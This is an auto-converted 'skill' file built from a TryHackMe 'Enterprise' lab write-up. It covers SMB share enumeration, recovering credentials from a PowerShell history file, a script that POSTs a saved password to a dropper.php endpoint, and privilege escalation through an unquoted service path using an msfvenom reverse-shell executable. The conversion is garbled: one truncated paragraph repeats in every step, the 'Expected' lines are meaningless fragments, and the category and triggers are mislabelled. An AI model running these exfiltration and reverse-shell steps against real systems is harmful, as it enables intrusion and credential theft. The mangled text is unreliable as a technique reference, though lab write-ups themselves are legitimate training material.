---
id: challenge-enterprise-7f3639
name: Enterprise
description: We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to convert it so john can understand, and crack with john but unfortunaly it take long time. let it crack a
category: crypto
triggers: [enterprise, rsa, unknown]
tools: [nmap, curl, file, john, smbclient]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-0436e991419c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Enterprise

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-0436e991419c.json` (`TECH-06A4FA0433476A00`)
**Source validation:** `imported`

## When to use

- Enterprise
- rsa
- Unknown

## Steps

### 1. User Flag

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to conv

```bash
└─$ smbclient //enterprise.thm/Docs

lpcfg_do_global_parameter: WARNING: The "client use spnego" option is deprecated
lpcfg_do_global_parameter: WARNING: The "client ntlmv2 auth" option is deprecated
Enter WORKGROUP\mercy's password:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Mar 15 08:17:35 2021
  ..                                  D        0  Mon Mar 15 08:17:35 2021
  RSA-Secured-Credentials.xlsx        A    15360  Mon Mar 15 08:16:54 2021
  RSA-Secured-Document-PII.docx       A    18432  Mon Mar 15 08:15:24 2021

                15587583 blocks of size 4096. 9889662 blocks available
smb: \>
```

**Expected:** outputfile hashes -dc-ip enterprise.

### 2. User Flag (command 2)

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to conv

```bash
└─$ smbclient //enterprise.thm/Users

smb: \LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline\> ls
  .                                   D        0  Fri Mar 12 09:30:39 2021
  ..                                  D        0  Fri Mar 12 09:30:39 2021
  Consolehost_hisory.txt              A      424  Fri Mar 12 09:21:46 2021

                15587583 blocks of size 4096. 9905588 blocks available
smb: \LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline\>
```

**Expected:** outputfile hashes -dc-ip enterprise.

### 3. User Flag (command 3)

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to conv

```bash
cd C:\
mkdir monkey
cd monkey
cd ..
cd ..
cd ..
cd D:
cd D:
cd D:
D:\
mkdir temp
cd temp
echo "replication:101RepAdmin123!!">private.txt
Invoke-WebRequest -Uri http://{target_ip}/payment-details.txt
more payment-details.txt
curl -X POST -H 'Cotent-Type: ascii/text' -d .\private.txt' http://{target_ip}/dropper.php?file=itsdone.txt
del private.txt
del payment-details.txt
cd ..
del temp
cd C:\
C:\
exit
```

**Expected:** outputfile hashes -dc-ip enterprise.

### 4. Root Flag (Administrator)

Need to escalate privilege better upload winPEAS.bat check for any escalation method. Look like it have unquoted service path vulnerability, create payload with msfvenom and upload to machine. Download the payload to Windows machine and start service also start msfconsole multi/handler listener.

```bash
PS c:\Users\bitbucket> curl /reverse.exe -o "C:\Programm Files (x86)\Zero Tier\Zero.exe"

PS c:\Users\bitbucket> Start-Service zerotieroneservice
```

**Expected:** msfvenom -p windows/x64/shell_reverse_tcp LHOST= LPORT= -f exe -o reverse.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload [-] No arch selected, selecting arch: x64 from the payload No encoder specified, outputting raw payload Payload size: 460 bytes Final size of exe file: 7168 bytes Saved as: reverse.exe

## Placeholders to review

`WARNING`, `WORKGROUP`, `PII`, `LAB`, `ADMIN`, `POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
